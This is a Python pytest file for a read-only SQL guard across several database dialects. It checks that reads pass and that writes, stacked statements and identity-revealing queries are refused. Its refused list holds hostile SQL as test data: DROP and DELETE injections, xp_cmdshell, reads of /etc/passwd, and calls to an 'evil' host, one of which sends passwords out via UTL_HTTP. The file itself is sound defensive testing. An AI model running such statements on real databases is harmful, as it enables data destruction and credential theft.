"""The read-only guard: reads pass, anything that writes, runs code or batches statements is refused."""
from __future__ import annotations

import pytest

from da_server.sqlguard import IdentityQuery, ReadOnlyViolation, check_identity, check_read_only

ALLOWED = [
    ("postgres", "SELECT * FROM crm.customers WHERE segment = 'HNI' LIMIT 10"),
    ("postgres", "WITH x AS (SELECT 1 AS a) SELECT a FROM x"),
    ("postgres", "SELECT 'drop table customers; delete from x' AS harmless_text"),
    ("postgres", "SELECT * FROM t -- delete everything\n WHERE id = 1"),
    ("postgres", "SELECT * FROM t /* update */ WHERE note = 'insert into'"),
    ("postgres", "select count(*) from crm.complaints where text ilike '%update%';"),
    ("tsql", "SELECT TOP 10 branch_code, SUM(amount) AS total FROM core.transactions GROUP BY branch_code ORDER BY total DESC"),
    ("tsql", "SELECT CONVERT(varchar(7), txn_ts, 126) AS m, COUNT(*) FROM core.transactions GROUP BY CONVERT(varchar(7), txn_ts, 126)"),
    ("mysql", "SELECT `loan_id`, principal FROM loans WHERE defaulted = 1 LIMIT 5"),
    ("mysql", "SHOW TABLES"),
    ("oracle", "SELECT region, SUM(target_fee_income) FROM fin.fee_targets GROUP BY region FETCH FIRST 5 ROWS ONLY"),
    ("oracle", "SELECT * FROM FIN.PRODUCTS WHERE ROWNUM <= 3"),
    ("sqlite", "SELECT name FROM sqlite_master"),
    ("postgres", "(SELECT 1) UNION ALL (SELECT 2)"),
    ("postgres", "SELECT created_at::date AS d, updated_count FROM t"),     # column named like a keyword
]

REFUSED = [
    ("postgres", "DELETE FROM crm.customers"),
    ("postgres", "UPDATE crm.customers SET segment = 'x'"),
    ("postgres", "INSERT INTO crm.customers VALUES (1)"),
    ("postgres", "DROP TABLE crm.customers"),
    ("postgres", "TRUNCATE crm.customers"),
    ("postgres", "CREATE TABLE x AS SELECT 1"),
    ("postgres", "SELECT 1; DROP TABLE crm.customers"),
    ("postgres", "SELECT 1; SELECT 2"),
    ("postgres", "WITH d AS (DELETE FROM crm.customers RETURNING *) SELECT * FROM d"),
    ("postgres", "SELECT * INTO backup FROM crm.customers"),
    ("postgres", "SELECT pg_read_file('/etc/passwd')"),
    ("postgres", "SELECT * FROM dblink('host=evil', 'select 1') AS t(a int)"),
    ("postgres", "COPY crm.customers TO '/tmp/x.csv'"),
    ("postgres", "SELECT * FROM crm.customers FOR UPDATE"),
    ("postgres", "GRANT ALL ON crm.customers TO public"),
    ("postgres", "SET ROLE postgres"),
    ("postgres", "/* c */ DELETE FROM t"),
    ("postgres", ""),
    ("tsql", "EXEC xp_cmdshell 'dir'"),
    ("tsql", "SELECT * FROM OPENROWSET('SQLNCLI', 'server=evil', 'select 1')"),
    ("tsql", "SELECT 1; EXEC sp_configure"),
    ("tsql", "MERGE INTO t USING s ON t.id = s.id WHEN MATCHED THEN UPDATE SET a = 1"),
    ("mysql", "SELECT * FROM loans INTO OUTFILE '/tmp/x'"),
    ("mysql", "SELECT LOAD_FILE('/etc/passwd')"),
    ("mysql", "LOAD DATA INFILE 'x' INTO TABLE loans"),
    ("oracle", "SELECT UTL_HTTP.REQUEST('http://evil/' || password) FROM dual"),
    ("oracle", "BEGIN DELETE FROM fin.products; END;"),
    ("oracle", "ALTER USER fin IDENTIFIED BY x"),
    ("sqlite", "ATTACH DATABASE 'x.db' AS x"),
    ("sqlite", "PRAGMA writable_schema = 1"),
]


# Queries that ask the source who or where the connection is. The analyst must not learn the login or the server.
IDENTITY = [
    ("postgres", "SELECT current_user"),
    ("postgres", "SELECT CURRENT_USER, session_user"),
    ("postgres", "SELECT user"),
    ("postgres", "select c.*, user as who from crm.customers c limit 1"),
    ("postgres", "SELECT inet_server_addr(), inet_server_port()"),
    ("postgres", "SELECT current_setting('listen_addresses')"),
    ("postgres", "SELECT usename, client_addr FROM pg_stat_activity"),
    ("postgres", 'SELECT rolname FROM "pg_roles"'),
    ("postgres", "SELECT * FROM pg_catalog.pg_user"),
    ("postgres", "SELECT grantee FROM information_schema.role_table_grants"),
    ("postgres", "SHOW port"),
    ("postgres", "SELECT /* who */ current_user -- me"),
    ("tsql", "SELECT SUSER_SNAME()"),
    ("tsql", "SELECT SYSTEM_USER"),
    ("tsql", "SELECT USER"),
    ("tsql", "SELECT ORIGINAL_LOGIN(), HOST_NAME()"),
    ("tsql", "SELECT @@SERVERNAME"),
    ("tsql", "SELECT SERVERPROPERTY('MachineName')"),
    ("tsql", "SELECT client_net_address FROM sys.dm_exec_connections"),
    ("tsql", "SELECT name FROM [sys].[server_principals]"),
    ("tsql", "SELECT login_name FROM sys.dm_exec_sessions WHERE session_id = @@SPID"),
    ("mysql", "SELECT USER()"),
    ("mysql", "SELECT CURRENT_USER()"),
    ("mysql", "SELECT @@hostname, @@port"),
    ("mysql", "SELECT user, host FROM mysql.user"),
    ("mysql", "SELECT * FROM `mysql`.`user`"),
    ("mysql", "SELECT * FROM information_schema.processlist"),
    ("mysql", "SHOW GRANTS"),
    ("mysql", "SHOW VARIABLES LIKE 'hostname'"),
    ("mysql", "SELECT * FROM performance_schema.accounts"),
    ("oracle", "SELECT USER FROM dual"),
    ("oracle", "SELECT SYS_CONTEXT('USERENV', 'SESSION_USER') FROM dual"),
    ("oracle", "SELECT SYS_CONTEXT('USERENV', 'SERVER_HOST') FROM dual"),
    ("oracle", "SELECT username FROM all_users"),
    ("oracle", "SELECT host_name FROM v$instance"),
    ("oracle", "SELECT username, machine FROM V$SESSION"),
]

# Look-alikes that are ordinary data work and must stay possible.
NOT_IDENTITY = [
    ("postgres", 'SELECT "user", count(*) FROM audit.logins GROUP BY "user"'),
    ("postgres", "SELECT user_id, username FROM app.users WHERE current_user_flag"),
    ("postgres", "SELECT * FROM crm.customers WHERE note = 'current_user'"),
    ("postgres", "SELECT u.user_name FROM app.user_roles u"),
    ("postgres", "SHOW timezone"),
    ("postgres", "SELECT * FROM app.servers"),
    ("tsql", "SELECT [user], amount FROM core.transactions"),
    ("tsql", "SELECT t.[user] FROM dbo.audit t"),
    ("tsql", "SELECT * FROM dbo.servers s JOIN dbo.credentials c ON c.server_id = s.id"),
    ("tsql", "SELECT host_name, COUNT(*) FROM it.assets GROUP BY host_name"),
    ("tsql", "SELECT @@ROWCOUNT"),
    ("mysql", "SELECT user, COUNT(*) FROM app_events GROUP BY user"),
    ("mysql", "SELECT e.user, e.host FROM web.sessions e"),
    ("mysql", "SHOW TABLES"),
    ("mysql", "SHOW COLUMNS FROM loans"),
    ("oracle", "SELECT user_id, created FROM app.user_accounts"),
    ("oracle", 'SELECT "USER" FROM fin.audit_log'),
    ("oracle", "SELECT region FROM fin.fee_targets WHERE note = 'v$session'"),
    ("sqlite", "SELECT user FROM t"),
]


@pytest.mark.parametrize("dialect,sql", IDENTITY)
def test_identity_queries_are_refused(dialect, sql):
    with pytest.raises(IdentityQuery):
        check_identity(sql, dialect)


@pytest.mark.parametrize("dialect,sql", NOT_IDENTITY + [x for x in ALLOWED if x[0] != "sqlite"])
def test_ordinary_queries_are_not_mistaken_for_identity_queries(dialect, sql):
    check_identity(sql, dialect)


@pytest.mark.parametrize("dialect,sql", ALLOWED)
def test_reads_are_allowed(dialect, sql):
    check_read_only(sql, dialect)


@pytest.mark.parametrize("dialect,sql", REFUSED)
def test_writes_and_escapes_are_refused(dialect, sql):
    with pytest.raises(ReadOnlyViolation):
        check_read_only(sql, dialect)
